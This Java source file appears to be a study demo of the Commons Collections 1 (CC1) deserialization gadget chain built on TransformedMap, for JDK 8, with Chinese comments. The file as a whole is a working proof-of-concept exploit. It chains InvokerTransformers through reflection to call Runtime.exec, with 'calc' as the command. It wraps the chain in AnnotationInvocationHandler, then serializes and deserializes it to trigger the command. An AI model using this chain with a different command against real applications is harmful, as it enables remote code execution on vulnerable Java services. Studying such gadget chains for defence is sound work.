package com.nk7.cc.demo;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.util.HashMap;
import java.util.Map;

/**
 * CC1 TransformedMap 链完整 POC (JDK 8)
 */
public class TransformedMapTriggerTraceDemo {

    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer(
                        "getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", new Class[0]}
                ),
                new InvokerTransformer(
                        "invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, new Object[0]}
                ),
                new InvokerTransformer(
                        "exec",
                        new Class[]{String.class},
                        new Object[]{"calc"}  // Mac 改成 "open -a Calculator"
                ),
        };
        Transformer transformerChain = new ChainedTransformer(transformers);

        Map innerMap = new HashMap();
        innerMap.put("value", "xxx");
        Map outerMap = TransformedMap.decorate(innerMap, null, transformerChain);

        Class cls = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor constructor = cls.getDeclaredConstructor(Class.class, Map.class);
        constructor.setAccessible(true);
        Object obj = constructor.newInstance(Target.class, outerMap);

        serialize(obj);
        unserialize("ser.bin");
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String fileName) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(fileName));
        try {
            Object obj = ois.readObject();
            return obj;
        } catch (Exception e) {
            System.err.println("反序列化过程中出现异常:");
            e.printStackTrace();
            throw e;
        } finally {
            ois.close();
        }
    }
}